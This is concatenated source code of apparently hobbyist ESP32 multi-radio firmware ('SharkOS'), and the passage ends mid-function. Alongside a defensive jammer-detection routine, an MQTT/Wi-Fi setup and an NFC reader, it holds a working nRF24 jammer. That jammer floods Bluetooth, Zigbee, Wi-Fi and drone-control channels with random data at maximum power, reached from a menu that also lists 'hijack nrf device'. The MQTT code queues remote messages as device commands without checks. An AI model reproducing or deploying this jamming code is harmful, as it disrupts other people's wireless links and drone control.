void jammerDetectResetBaseline() {
  g_jamCalibrated = false;
  for (int i = 0; i < JAM_HIST_LEN; i++) g_jamHotBinHist[i] = -1;
  g_jamTargetedStreak = 0;
  g_jamFirstSeenMs = 0;
}

String jammerDetectScanOnce(int threshDbm, bool recalibrate, bool verifyFullSecond) {
  if (threshDbm > -25 || threshDbm < -98) threshDbm = -62;
  if (recalibrate) jammerDetectResetBaseline();

  int subDbm[JAM_SUBGHZ_BINS];
  for (int i = 0; i < JAM_SUBGHZ_BINS; i++) subDbm[i] = -110;

  // ── 1–3. Sub-GHz Dual-CC1101 Sweep (315 / 433 / 868 / 915 MHz) ──────────
  bool useR1 = radioOk_cc1101_1;
  bool useR2 = radioOk_cc1101_2;
  if (useR1) jamPrepCc1101Rx(cc1101_driver_1);
  if (useR2) jamPrepCc1101Rx(cc1101_driver_2);

  if (useR1 && useR2) {
    // Split 16 bins across both radios in parallel!
    for (int i = 0; i < 8; i++) {
      int b1 = i;
      int b2 = i + 8;
      cc1101_driver_1.SpiStrobe(CC1101_SIDLE);
      cc1101_driver_2.SpiStrobe(CC1101_SIDLE);
      cc1101_driver_1.setMHZ(kJamSubGhzMhz[b1]);
      cc1101_driver_2.setMHZ(kJamSubGhzMhz[b2]);
      cc1101_driver_1.SpiStrobe(CC1101_SRX);
      cc1101_driver_2.SpiStrobe(CC1101_SRX);
      delayMicroseconds(1400);
      subDbm[b1] = jamRawToDbm(cc1101_driver_1.SpiReadStatus(CC1101_RSSI));
      subDbm[b2] = jamRawToDbm(cc1101_driver_2.SpiReadStatus(CC1101_RSSI));
      cc1101_driver_1.SpiStrobe(CC1101_SIDLE);
      cc1101_driver_2.SpiStrobe(CC1101_SIDLE);
    }
  } else if (useR1 || useR2) {
    ELECHOUSE_CC1101 &drv = useR1 ? cc1101_driver_1 : cc1101_driver_2;
    for (int i = 0; i < JAM_SUBGHZ_BINS; i++) {
      subDbm[i] = jamReadCc1101BinDbm(drv, kJamSubGhzMhz[i]);
    }
  }
  digitalWrite(CC1101_1_CS, HIGH);
  digitalWrite(CC1101_2_CS, HIGH);

  if (!g_jamCalibrated) {
    for (int i = 0; i < JAM_SUBGHZ_BINS; i++) {
      // Cap initial baseline at -78 dBm so calibrating DURING an active jammer still catches it!
      g_jamBaseSub[i] = (subDbm[i] > -78) ? -88 : (int8_t)subDbm[i];
    }
    g_jamCalibrated = true;
  }

  int hotSubCount = 0;
  int peakSubIdx = 0;
  int peakSubDbm = -120;
  int peak315 = -120, peak433 = -120, peak915 = -120;
  for (int i = 0; i < JAM_SUBGHZ_BINS; i++) {
    int d = subDbm[i];
    if (i <= 4 && d > peak315) peak315 = d;
    else if (i <= 10 && d > peak433) peak433 = d;
    else if (i >= 11 && d > peak915) peak915 = d;

    if (d > peakSubDbm) { peakSubDbm = d; peakSubIdx = i; }
    bool above = (d >= threshDbm) || (d >= (int)g_jamBaseSub[i] + 22 && d >= threshDbm - 8);
    if (above) hotSubCount++;
  }

  // Measure duty-cycle persistence on the hottest Sub-GHz channel (8 rapid dwells over ~10 ms)
  int subDutyPct = 0;
  if ((useR1 || useR2) && peakSubDbm >= threshDbm - 8) {
    ELECHOUSE_CC1101 &pDrv = useR1 ? cc1101_driver_1 : cc1101_driver_2;
    pDrv.SpiStrobe(CC1101_SIDLE);
    pDrv.setMHZ(kJamSubGhzMhz[peakSubIdx]);
    pDrv.SpiStrobe(CC1101_SRX);
    delayMicroseconds(1200);
    int hits = 0;
    int gate = (threshDbm - 4 < (int)g_jamBaseSub[peakSubIdx] + 18) ? threshDbm - 4 : ((int)g_jamBaseSub[peakSubIdx] + 18);
    for (int s = 0; s < 8; s++) {
      int r = jamRawToDbm(pDrv.SpiReadStatus(CC1101_RSSI));
      if (r >= gate) hits++;
      delayMicroseconds(900);
    }
    pDrv.SpiStrobe(CC1101_SIDLE);
    digitalWrite(CC1101_1_CS, HIGH);
    digitalWrite(CC1101_2_CS, HIGH);
    subDutyPct = (hits * 100) / 8;
  }

  // ── 4. LoRa 868 / 915 MHz CSS Ambient Noise Check (LLCC68 on HSPI) ───────
  int loraPeakDbm = -120;
  int loraHotBins = 0;
  float loraPeakMhz = 915.0f;
  if (radioOk_lora) {
    static const float kLoraCh[4] = { 868.1f, 903.9f, 915.0f, 923.3f };
    digitalWrite(CC1101_2_CS, HIGH);
    digitalWrite(L_TXEN, LOW);
    digitalWrite(L_RXEN, HIGH);
    for (int c = 0; c < 4; c++) {
      lora.setFrequency(kLoraCh[c]);
      lora.startReceive();
      delay(3);
      int r = (int)lora.getRSSI(false);
      if (r < -125 || r > 0) r = -110;
      if (r > loraPeakDbm) { loraPeakDbm = r; loraPeakMhz = kLoraCh[c]; }
      if (r >= threshDbm) loraHotBins++;
    }
    lora.standby();
    digitalWrite(L_RXEN, LOW);
    digitalWrite(LORA_NSS, HIGH);
  }

  // ── 5. nRF24 2.4 GHz Raw 126-Channel Carrier Sweep (2400–2525 MHz) ───────
  int nrfHotCh = 0;
  int nrfPeakCh = -1;
  int nrfPeakHits = 0;
  if (radioOk_nrf24) {
    digitalWrite(CC1101_1_CS, HIGH);
    digitalWrite(PN532SS_PIN, HIGH);
    radio1.startListening();
    for (uint8_t ch = 0; ch < 126; ch += 2) {
      int h = 0;
      for (int k = 0; k < 3; k++) {
        radio1.setChannel(ch);
        delayMicroseconds(130);
        if (radio1.testRPD()) h++;
      }
      if (h >= 2) nrfHotCh++;
      if (h > nrfPeakHits) { nrfPeakHits = h; nrfPeakCh = ch; }
    }
    radio1.stopListening();
    digitalWrite(CSN1_PIN, HIGH);
  }

  // ── 6. Wi-Fi 2.4 GHz Deauth / Congestion Snapshot ────────────────────────
  uint32_t deauthDelta = g_wifiDeauthCount;
  g_wifiDeauthCount = 0;
  uint32_t mgmtDelta = g_wifiMgmtBurst;
  g_wifiMgmtBurst = 0;
  // Also check current AP/STA RSSI & cached Wi-Fi scan density without blocking BLE
  int wifiStrongAps = 0;
  int wifiPeakDbm = -95;
  int nScan = WiFi.scanComplete();
  for (int i = 0; i < nScan; i++) {
    int wr = WiFi.RSSI(i);
    if (wr > wifiPeakDbm) wifiPeakDbm = wr;
    if (wr >= -32) wifiStrongAps++;
  }
  bool wifiJammed = (deauthDelta >= 4) || (mgmtDelta >= 140);

  // ── 7. BLE 2.4 GHz Adv Spam / Saturation Check ───────────────────────────
  int bleSpamScore = 0;
  int bleHotCount = 0;
  for (size_t i = 0; i < blescanner_devices.size(); i++) {
    if (blescanner_devices[i].rssi >= -30) bleHotCount++;
    const String &m = blescanner_devices[i].manufacturer;
    // Detect classic BLE proximity spam bursts (Apple Continuity 4C00, FastPair, SwiftPair 0600)
    if (m.startsWith("4C0007") || m.startsWith("4C000F") || m.startsWith("060003")) bleSpamScore++;
  }
  bool bleJammed = (bleSpamScore >= 6) || (blescanner_devices.size() >= 38 && bleHotCount >= 8);

  // ── 8. IR 38 kHz Optical Saturation & NFC 13.56 MHz External Field ───────
  static bool g_irEverHigh = false;
  int irLowHits = 0;
  for (int i = 0; i < 32; i++) {
    int v = digitalRead(irrecivepin);
    if (v == HIGH) g_irEverHigh = true;
    else irLowHits++;
    delayMicroseconds(110);
  }
  int irDutyPct = g_irEverHigh ? ((irLowHits * 100) / 32) : 0;
  bool irJammed = g_irEverHigh && (irDutyPct >= 75); // Active-LOW IR receiver pinned low by continuous 38kHz carrier
  bool nfcExtField = jamCheckNfcExternalField();

  // ── Rolling Sweep History & Threat Classification ────────────────────────
  int curHotBin = (hotSubCount > 0 && subDutyPct >= 50) ? peakSubIdx : -1;
  g_jamHotBinHist[g_jamHistPos % JAM_HIST_LEN] = (int8_t)curHotBin;
  g_jamHistPos++;

  // Count distinct hot Sub-GHz bins seen across the rolling 6-pass window
  int distinctHistBins = 0;
  float minSweepMhz = 9999.0f, maxSweepMhz = 0.0f;
  for (int i = 0; i < JAM_HIST_LEN; i++) {
    int b = g_jamHotBinHist[i];
    if (b < 0) continue;
    bool seenBefore = false;
    for (int j = 0; j < i; j++) {
      if (g_jamHotBinHist[j] == b) { seenBefore = true; break; }
    }
    if (!seenBefore) {
      distinctHistBins++;
      if (kJamSubGhzMhz[b] < minSweepMhz) minSweepMhz = kJamSubGhzMhz[b];
      if (kJamSubGhzMhz[b] > maxSweepMhz) maxSweepMhz = kJamSubGhzMhz[b];
    }
  }

  int jammedDomains = 0;
  if (hotSubCount > 0 && subDutyPct >= 50) jammedDomains++;
  if (loraHotBins > 0) jammedDomains++;
  if (nrfHotCh >= 3) jammedDomains++;
  if (wifiJammed) jammedDomains++;
  if (bleJammed) jammedDomains++;
  if (irJammed) jammedDomains++;
  if (nfcExtField) jammedDomains++;

  const char *mode = "clear";
  String detail = "All monitored RF & optical bands nominal";
  float targetMhz = 0.0f;

  bool isSweep = (hotSubCount >= 3 && subDutyPct >= 50) ||
                 (distinctHistBins >= 3) ||
                 (loraHotBins >= 3) ||
                 (nrfHotCh >= 8) ||
                 (jammedDomains >= 2);

  bool isTargeted = !isSweep && (
                    (hotSubCount >= 1 && subDutyPct >= 62) ||
                    (loraHotBins >= 1) ||
                    (nrfHotCh >= 2) ||
                    wifiJammed || bleJammed || irJammed || nfcExtField);

  // Require signal persistence > 1.0s before reporting any positive jammer alert
  bool rawDetected = isSweep || isTargeted;
  if (!rawDetected) {
    g_jamFirstSeenMs = 0;
  } else {
    if (g_jamFirstSeenMs == 0) g_jamFirstSeenMs = millis();
    if (verifyFullSecond && (millis() - g_jamFirstSeenMs) <= 1050) {
      // Hold/re-sample over > 1.05s for single-shot 1x Check
      bool persisted = true;
      for (int chk = 0; chk < 5; chk++) {
        delay(220);
        if (hotSubCount >= 1 && (useR1 || useR2)) {
          ELECHOUSE_CC1101 &pDrv = useR1 ? cc1101_driver_1 : cc1101_driver_2;
          jamPrepCc1101Rx(pDrv);
          int r = jamReadCc1101BinDbm(pDrv, kJamSubGhzMhz[peakSubIdx]);
          digitalWrite(CC1101_1_CS, HIGH);
          digitalWrite(CC1101_2_CS, HIGH);
          if (r < threshDbm - 4) { persisted = false; break; }
        } else if (loraHotBins >= 1 && radioOk_lora) {
          digitalWrite(CC1101_2_CS, HIGH);
          digitalWrite(L_TXEN, LOW);
          digitalWrite(L_RXEN, HIGH);
          lora.setFrequency(loraPeakMhz);
          lora.startReceive();
          delay(3);
          int r = (int)lora.getRSSI(false);
          lora.standby();
          digitalWrite(L_RXEN, LOW);
          digitalWrite(LORA_NSS, HIGH);
          if (r < threshDbm - 4) { persisted = false; break; }
        } else if (irJammed) {
          if (digitalRead(irrecivepin) != LOW) { persisted = false; break; }
        } else if (nfcExtField) {
          if (!jamCheckNfcExternalField()) { persisted = false; break; }
        }
      }
      if (!persisted) {
        isSweep = false;
        isTargeted = false;
        g_jamFirstSeenMs = 0;
        detail = "Transient signal (<1.0s) — cleared";
      }
    } else if ((millis() - g_jamFirstSeenMs) <= 1000) {
      // Continuous guard: wait for signal to remain active past 1.0s
      isSweep = false;
      isTargeted = false;
      detail = "Candidate signal (<1.0s) — verifying persistence...";
    }
  }

  if (isSweep) {
    mode = "sweep";
    g_jamTargetedStreak = 0;
    if (nrfHotCh >= 8) {
      detail = String("2.4 GHz Barrage/Sweep (") + String(nrfHotCh * 2) + " ch hot)";
      targetMhz = 2400.0f + (nrfPeakCh >= 0 ? nrfPeakCh : 40);
    } else if (distinctHistBins >= 3) {
      detail = String("Frequency-Sweep ") + String(minSweepMhz, 1) + "–" + String(maxSweepMhz, 1) + " MHz (" + String(distinctHistBins) + " hops)";
      targetMhz = kJamSubGhzMhz[peakSubIdx];
    } else if (jammedDomains >= 2) {
      detail = String("Multi-Band Jamming (") + String(jammedDomains) + " radio domains active)";
      targetMhz = kJamSubGhzMhz[peakSubIdx];
    } else {
      detail = String("Broadband Sub-GHz (") + String(hotSubCount) + " bins >= " + String(threshDbm) + " dBm)";
      targetMhz = kJamSubGhzMhz[peakSubIdx];
    }
    setColor(255, 0, 180); // Magenta alert flash
  } else if (isTargeted) {
    g_jamTargetedStreak++;
    mode = "targeted";
    if (hotSubCount >= 1 && subDutyPct >= 62) {
      targetMhz = kJamSubGhzMhz[peakSubIdx];
      detail = String("Targeted Carrier @ ") + String(targetMhz, 2) + " MHz (" + String(peakSubDbm) + " dBm, " + String(subDutyPct) + "% duty)";
    } else if (loraHotBins >= 1) {
      targetMhz = loraPeakMhz;
      detail = String("Targeted LoRa Noise @ ") + String(loraPeakMhz, 1) + " MHz (" + String(loraPeakDbm) + " dBm)";
    } else if (nrfHotCh >= 2) {
      targetMhz = 2400.0f + nrfPeakCh;
      detail = String("Targeted 2.4 GHz Carrier @ ") + String((int)targetMhz) + " MHz";
    } else if (wifiJammed) {
      targetMhz = 2437.0f;
      detail = String("Wi-Fi 802.11 Deauth/Mgmt Flood (") + String(deauthDelta) + " deauth frames)";
    } else if (bleJammed) {
      targetMhz = 2426.0f;
      detail = String("BLE 2.4 GHz Adv Spam/Flood (score ") + String(bleSpamScore) + ")";
    } else if (irJammed) {
      targetMhz = 0.038f;
      detail = String("IR 38 kHz Optical Jammer (") + String(irDutyPct) + "% carrier saturation)";
    } else if (nfcExtField) {
      targetMhz = 13.56f;
      detail = "External 13.56 MHz HF Carrier Field Active";
    }
    setColor(255, 40, 0); // Red-orange alert flash
  } else {
    g_jamTargetedStreak = 0;
    if (hotSubCount >= 1 && subDutyPct > 0 && subDutyPct < 62) {
      detail = String("Brief packet burst @ ") + String(kJamSubGhzMhz[peakSubIdx], 2) + " MHz (" + String(subDutyPct) + "% duty — not a jammer)";
    }
  }

  JsonDocument doc;
  JsonObject j = doc["jammer_detect"].to<JsonObject>();
  j["mode"]       = mode; // "clear" | "targeted" | "sweep"
  j["detail"]     = detail;
  j["target_mhz"] = serialized(String(targetMhz, 2));
  j["thresh"]     = threshDbm;
  j["sub_duty"]   = subDutyPct;
  j["hot_bins"]   = hotSubCount;
  j["sweep_hops"] = distinctHistBins;

  JsonObject bands = j["bands"].to<JsonObject>();
  bands["sub315"] = peak315;
  bands["sub433"] = peak433;
  bands["sub915"] = peak915;
  bands["lora"]   = radioOk_lora ? loraPeakDbm : -127;
  bands["wifi_deauth"] = (int)deauthDelta;
  bands["wifi_peak"]   = wifiPeakDbm;
  bands["ble_spam"]    = bleSpamScore;
  bands["nrf_hot"]     = radioOk_nrf24 ? (nrfHotCh * 2) : -1;
  bands["ir_duty"]     = irDutyPct;
  bands["nfc_ext"]     = nfcExtField ? 1 : 0;

  JsonArray binsArr = j["bins"].to<JsonArray>();
  for (int i = 0; i < JAM_SUBGHZ_BINS; i++) {
    binsArr.add(subDbm[i]);
  }

  String out;
  serializeJson(doc, out);
  return out;
}

#line 1 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\mqtt_wifi.ino"
#include "globals.h"
#include "events.h"
#include <WiFi.h>
#include <PubSubClient.h>
#include <ArduinoJson.h>

// Persisted config
static String cfg_ssid;
static String cfg_wpwd;
static String cfg_mhost;
static int    cfg_mport = 1883;
static String cfg_muser;
static String cfg_mpwd;

static WiFiClient   wifiClient;
static PubSubClient mqttClient(wifiClient);

static bool wifi_enabled   = false;
static bool wifi_suspended = false;

static unsigned long last_wifi_attempt_ms = 0;
static unsigned long last_mqtt_attempt_ms = 0;
static const unsigned long WIFI_RETRY_MS = 15000;
static const unsigned long MQTT_RETRY_MS = 10000;

// Receives MQTT messages and feeds them through the same events queue as BLE
static void onMqttMessage(char *topic, byte *payload, unsigned int length) {
  String msg;
  msg.reserve(length);
  for (unsigned int i = 0; i < length; i++) msg += (char)payload[i];
  Serial.printf("[MQTT] cmd on %s: %s\n", topic, msg.c_str());
  events_enqueue_command(msg);
}

static void applyMqttServer() {
  if (cfg_mhost.isEmpty()) return;
  mqttClient.setServer(cfg_mhost.c_str(), cfg_mport);
  mqttClient.setCallback(onMqttMessage);
  mqttClient.setKeepAlive(30);
  mqttClient.setSocketTimeout(5);
}

static bool doMqttConnect() {
  if (cfg_mhost.isEmpty()) return false;
  String cid = "sharkos-" + String((uint32_t)(ESP.getEfuseMac() & 0xFFFFFFFF), HEX);
  bool ok = cfg_muser.isEmpty()
    ? mqttClient.connect(cid.c_str())
    : mqttClient.connect(cid.c_str(), cfg_muser.c_str(), cfg_mpwd.c_str());
  if (ok) {
    mqttClient.subscribe("sharkos/cmd");
    Serial.printf("[MQTT] connected → %s:%d (sub: sharkos/cmd)\n",
                  cfg_mhost.c_str(), cfg_mport);
  } else {
    Serial.printf("[MQTT] connect failed rc=%d, retry in %lus\n",
                  mqttClient.state(), MQTT_RETRY_MS / 1000);
  }
  return ok;
}

// ── Public API ───────────────────────────────────────────────────────────────

void wifiMqttSetup() {
  Preferences p;
  p.begin("wmcfg", true);
  cfg_ssid  = p.getString("ssid",  "");
  cfg_wpwd  = p.getString("wpwd",  "");
  cfg_mhost = p.getString("mhost", "");
  cfg_mport = (int)p.getInt("mport", 1883);
  cfg_muser = p.getString("muser", "");
  cfg_mpwd  = p.getString("mpwd",  "");
  p.end();

  if (cfg_ssid.isEmpty()) {
    Serial.println("[WiFi] no SSID configured — managed WiFi disabled");
    return;
  }
  wifi_enabled = true;
  applyMqttServer();

  WiFi.mode(WIFI_STA);
  WiFi.setAutoReconnect(false);
  WiFi.begin(cfg_ssid.c_str(), cfg_wpwd.c_str());
  last_wifi_attempt_ms = millis();
  Serial.printf("[WiFi] connecting to '%s' (MQTT → %s:%d)\n",
                cfg_ssid.c_str(), cfg_mhost.c_str(), cfg_mport);
}

void wifiMqttLoop() {
  if (!wifi_enabled || wifi_suspended) return;

  unsigned long now = millis();

  // ── WiFi reconnect ───────────────────────────────────────────────────────
  if (WiFi.status() != WL_CONNECTED) {
    if (now - last_wifi_attempt_ms >= WIFI_RETRY_MS) {
      last_wifi_attempt_ms = now;
      Serial.printf("[WiFi] reconnecting to '%s'...\n", cfg_ssid.c_str());
      WiFi.begin(cfg_ssid.c_str(), cfg_wpwd.c_str());
    }
    return; // no WiFi → no MQTT
  }

  // ── MQTT reconnect / loop ────────────────────────────────────────────────
  if (!mqttClient.connected()) {
    if (now - last_mqtt_attempt_ms >= MQTT_RETRY_MS) {
      last_mqtt_attempt_ms = now;
      doMqttConnect();
    }
  } else {
    mqttClient.loop();
  }
}

void wifiMqttConfig(const String &ssid, const String &wpwd,
                    const String &mhost, int mport,
                    const String &muser, const String &mpwd) {
  cfg_ssid  = ssid;
  cfg_wpwd  = wpwd;
  cfg_mhost = mhost;
  cfg_mport = mport;
  cfg_muser = muser;
  cfg_mpwd  = mpwd;

  Preferences p;
  p.begin("wmcfg", false);
  p.putString("ssid",  ssid);
  p.putString("wpwd",  wpwd);
  p.putString("mhost", mhost);
  p.putInt   ("mport", mport);
  p.putString("muser", muser);
  p.putString("mpwd",  mpwd);
  p.end();

  if (mqttClient.connected()) mqttClient.disconnect();
  applyMqttServer();

  if (!ssid.isEmpty()) {
    wifi_enabled = true;
    WiFi.disconnect(false);
    WiFi.mode(WIFI_STA);
    WiFi.setAutoReconnect(false);
    WiFi.begin(ssid.c_str(), wpwd.c_str());
    last_wifi_attempt_ms = millis();
    last_mqtt_attempt_ms = 0;
    Serial.printf("[WiFi] config updated: SSID='%s' MQTT=%s:%d\n",
                  ssid.c_str(), mhost.c_str(), mport);
  }
}

void wifiMqttSuspend() {
  if (!wifi_enabled || wifi_suspended) return;
  wifi_suspended = true;
  if (mqttClient.connected()) mqttClient.disconnect();
  WiFi.disconnect(false);
  Serial.println("[WiFi] suspended for radio action");
}

void wifiMqttResume() {
  if (!wifi_enabled || !wifi_suspended) return;
  wifi_suspended = false;
  last_wifi_attempt_ms = millis() - WIFI_RETRY_MS; // trigger immediate reconnect
  last_mqtt_attempt_ms = 0;
  Serial.println("[WiFi] resuming after radio action");
}

bool wifiMqttIsConnected() {
  return WiFi.status() == WL_CONNECTED && mqttClient.connected();
}

#line 1 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\nfc-menu.ino"
#include "globals.h"
void nfc_init() {
  static bool initialized = false;

  if (!initialized) {
    Wire.begin();          // Use default SDA/SCL or specify custom pins
    nfc.begin();

    uint32_t versiondata = nfc.getFirmwareVersion();
    if (!versiondata) {
      Serial.println("PN532 not found");
      return;
    }

    nfc.SAMConfig();       // NFC module ready
    initialized = true;
  }

  uint8_t uid[7];    // Buffer to store the returned UID
  uint8_t uidLength;

  Serial.println("Waiting for an NFC tag...");

  if (nfc.readPassiveTargetID(PN532_MIFARE_ISO14443A, uid, &uidLength)) {
    Serial.print("UID: ");
    for (uint8_t i = 0; i < uidLength; i++) {
      if (uid[i] < 0x10) Serial.print("0");
      Serial.print(uid[i], HEX);
    }
    Serial.println();
  } else {
    Serial.println("No tag detected.");
  }
}

#line 1 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\nrf-jammer.ino"
#include "globals.h"
// Namespace for RF jamming control and menu
namespace nrf {
  bool stopDisrupting = false;

  const char* menuItems[] = {
    "Bluetooth",  // 0-78
    "Zigbee",     // 15-26 (channels 11-26)
    "Wi-Fi",      // 10-84 (ch 1-13)
    "Drones",     // 40-70 (based on DJI/FPV)
    "All"
  };

  const int menuLength = sizeof(menuItems) / sizeof(menuItems[0]);
  int currentPage = 0;
}






void jamChannels(const char* label, int startCh, int endCh) {
  byte data1[32], data2[32];
  for (int i = 0; i < 32; i++) {
    data1[i] = random(0, 256);
    data2[i] = random(0, 256);
  }

  for (int ch = startCh; ch <= endCh && !nrf::stopDisrupting; ch++) {
    // Status screen
    // u8g2.clearBuffer();
    // u8g2.setFont(u8g2_font_6x10_tr);
    // u8g2.drawStr(0, 10, "Disrupting:");
    // u8g2.setCursor(60, 10);
    // u8g2.print(label);
    // u8g2.setCursor(0, 30);
    // u8g2.print("Channel: ");
    // u8g2.print(ch);
    // u8g2.sendBuffer();

    unsigned long startTime = millis();
    while (millis() - startTime < DISRUPT_DURATION) {
      if (digitalRead(BTN_BACK) == LOW) {
        nrf::stopDisrupting = true;
        return;
      }
      radio1.setChannel(ch);
      radio1.stopListening();
      radio1.write(data1, sizeof(data1));
      delayMicroseconds(100);

      // radio2 removed — single nRF24 module
      delayMicroseconds(100);
    }
  }
}

void handleSelection(int item) {
  nrf::stopDisrupting = false;

  switch (item) {
    case 0:
      jamChannels("Bluetooth", 0, 78);
      break;
    case 1:
      jamChannels("Zigbee", 15, 26);
      break;
    case 2:
      jamChannels("Wi-Fi", 10, 84);
      break;
    case 3:
      jamChannels("Drones", 40, 70);
      break;
    case 4:
      jamChannels("All", 0, 84);
      break;
  }

  // u8g2.clearBuffer();
  // u8g2.drawStr(0, 10, nrf::stopDisrupting ? "Stopped" : "Done");
  // u8g2.sendBuffer();
  delay(1000);
}




void nrfdisruptor() {
  if (digitalRead(BTN_LEFT) == LOW) {
    nrf::currentPage = (nrf::currentPage - 1 + nrf::menuLength) % nrf::menuLength;
    // drawMenuPage(nrf::currentPage);
    delay(200);
  }

  if (digitalRead(BTN_RIGHT) == LOW) {
    nrf::currentPage = (nrf::currentPage + 1) % nrf::menuLength;
    // drawMenuPage(nrf::currentPage);
    delay(200);
  }

  if (digitalRead(BTN_SELECT) == LOW) {
    handleSelection(nrf::currentPage);
    // drawMenuPage(nrf::currentPage);
    delay(200);
  }
}



#line 1 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\nrf-scanner.ino"

  #include "globals.h"
// Constants
const uint8_t TOTAL_CHANNELS = 126;
const uint8_t SAMPLES = 4;

// Data arrays
uint8_t strength1[TOTAL_CHANNELS] = {0};
uint8_t strength2[TOTAL_CHANNELS] = {0};
uint16_t hits1[TOTAL_CHANNELS] = {0};
uint16_t hits2[TOTAL_CHANNELS] = {0};
uint8_t mostActive1 = 0;
uint8_t mostActive2 = 0;







void nrfscanner() {
  
  scanAll();
  // drawnrfGraph();
  delay(120);
}



void scanAll() {
  for (uint8_t ch = 0; ch < TOTAL_CHANNELS; ch++) {
    uint8_t r1 = 0, r2 = 0;

    for (uint8_t i = 0; i < SAMPLES; i++) {
      radio1.setChannel(ch);
      delayMicroseconds(130);
      if (radio1.testRPD()) {
        r1++;
        hits1[ch]++;
      }

      // radio2 removed — single nRF24 module
    }

    strength1[ch] = map(r1, 0, SAMPLES, 0, GRAPH_HEIGHT);
    strength2[ch] = map(r2, 0, SAMPLES, 0, GRAPH_HEIGHT);
  }

  uint16_t max1 = 0, max2 = 0;
  for (uint8_t ch = 0; ch < TOTAL_CHANNELS; ch++) {
    if (hits1[ch] > max1) {
      max1 = hits1[ch];
      mostActive1 = ch;
    }
    if (hits2[ch] > max2) {
      max2 = hits2[ch];
      mostActive2 = ch;
    }
  }
}

// void drawnrfGraph() {
//   u8g2.clearBuffer();

//   // Header
//   char label[32];
//   sprintf(label, "R1 %d:%d | R2 %d:%d", mostActive1, hits1[mostActive1], mostActive2, hits2[mostActive2]);
//   u8g2.drawStr(0, 8, label);

//   float channelStep = 125.0 / (SCREEN_WIDTH - 1);  // Ensure last pixel maps to ch=125

//   int prevY2 = -1;

//   for (uint8_t x = 0; x < SCREEN_WIDTH; x++) {
//     uint8_t ch = round(x * channelStep);
//     if (ch >= TOTAL_CHANNELS) continue;

//     uint8_t h1 = strength1[ch];
//     uint8_t h2 = strength2[ch];

//     // Smooth
//     if (ch > 0) {
//       h1 = (h1 + strength1[ch - 1]) / 2;
//       h2 = (h2 + strength2[ch - 1]) / 2;
//     }
//     if (ch < TOTAL_CHANNELS - 1) {
//       h1 = (h1 + strength1[ch + 1]) / 2;
//       h2 = (h2 + strength2[ch + 1]) / 2;
//     }

//     uint8_t y1 = GRAPH_HEIGHT - h1;
//     uint8_t y2 = GRAPH_HEIGHT - h2;

//     // Radio 1 - filled vertical bar
//     u8g2.drawVLine(x, y1, h1);

//     // Radio 2 - mountain graph (not filled)
//     if (prevY2 >= 0) {
//       u8g2.drawLine(x - 1, prevY2, x, y2);
//     }
//     prevY2 = y2;
//   }

//   // Base line
//   u8g2.drawLine(0, GRAPH_HEIGHT, SCREEN_WIDTH, GRAPH_HEIGHT);

//   // Channel labels
//   for (uint8_t ch = 0; ch <= 125; ch += 25) {
//     uint8_t x = round((float)ch / 125 * (SCREEN_WIDTH - 1));
//     sprintf(label, "%d", ch);
//     u8g2.drawStr(x, GRAPH_HEIGHT + 8, label);
//   }

//   u8g2.sendBuffer();
// }


#line 1 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\nrf-tools.ino"
#include "globals.h"
void handlenrftoolsmenu() {
  const char* menuItems[] = { "analyzer", "hijack nrf device" ,"2.4 ghz disruptor","jamm spes channel"};
  const int menuLength = sizeof(menuItems) / sizeof(menuItems[0]);
  const int visibleItems = 3;

  static int selectedItem = 0;
  static int scrollOffset = 0;

  static unsigned long lastInputTime = 0;
  if (millis() - lastInputTime > 150) {
    
  if (digitalRead(BTN_UP) == LOW) {
    selectedItem--;
    if (selectedItem < 0) selectedItem = menuLength - 1;
    scrollOffset = constrain(selectedItem - visibleItems + 1, 0, menuLength - visibleItems);
     lastInputTime = millis(); 
  }

  if (digitalRead(BTN_DOWN) == LOW) {
    selectedItem++;
    if (selectedItem >= menuLength) selectedItem = 0;
    scrollOffset = constrain(selectedItem - visibleItems + 1, 0, menuLength - visibleItems);
     lastInputTime = millis(); 
  }

  if (digitalRead(BTN_SELECT) == LOW) {
    switch (selectedItem) {
      case 0:

    


        radio1.setPALevel(RF24_PA_MAX);
        radio1.setDataRate(RF24_2MBPS);
        radio1.setAutoAck(false);

        radio1.startListening();
        runLoop(nrfscanner);
        break;
      case 1:
       
        break;
      case 2:
        radio1.setPALevel(RF24_PA_MAX);
        radio1.setDataRate(RF24_2MBPS);
        radio1.setAutoAck(false);

        //drawMenuPage(nrf::currentPage);

        runLoop(nrfdisruptor);
        break;

      case 3:
        updateRadios();
        //drawjammspeschannelMenu();
        runLoop(jammspecchannel);


        break;
     
    }
     lastInputTime = millis(); 
  }
  }

  // ===== عرض الشاشة =====
  //u8g2.clearBuffer();
  //u8g2.setFont(u8g2_font_7x14_tf); // Nice clean font

  for (int i = 0; i < visibleItems; i++) {
    int menuIndex = i + scrollOffset;
    if (menuIndex >= menuLength) break;

    int y = i * 20 + 16;

    // if (menuIndex == selectedItem) {
    //   u8g2.drawRBox(4, y - 12, 120, 16, 4); // Rounded highlight
    //   u8g2.setDrawColor(0); // black text on white box
    //   u8g2.drawStr(10, y, menuItems[menuIndex]);
    //   u8g2.setDrawColor(1);
    // } else {
    //   u8g2.drawStr(10, y, menuItems[menuIndex]);
    //}
  }

  int barX = 124;
  int spacing = 64 / menuLength;

  for (int i = 0; i < menuLength; i++) {
    int dotY = i * spacing + spacing / 2;
    if (i == selectedItem) {
      //u8g2.drawBox(barX, dotY - 3, 3, 6);
    } else {
      //u8g2.drawPixel(barX + 1, dotY);
    }
  }

  //u8g2.sendBuffer();
  
}












#line 1 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\packet-analyzer.ino"
#include "globals.h"
#define GRAPH_TOP       10
#define MAX_POINTS      128
#define SPIKE_THRESHOLD 30

struct SnifferGraph {
  uint8_t graphData[MAX_POINTS];
  uint8_t currentChannel = 1;
  volatile uint16_t packetCounter = 0;
  unsigned long lastChannelSwitch = 0;
  unsigned long lastUpdate = 0;
};

SnifferGraph sniffer;

void IRAM_ATTR snifferCallback(void *buf, wifi_promiscuous_pkt_type_t type) {
  if (type == WIFI_PKT_MGMT || type == WIFI_PKT_DATA || type == WIFI_PKT_CTRL) {
    sniffer.packetCounter++;
  }
}



void initSniffer(struct SnifferGraph &g) {
  WiFi.disconnect(true, true);
  esp_wifi_stop();
  delay(200);
  esp_wifi_deinit();

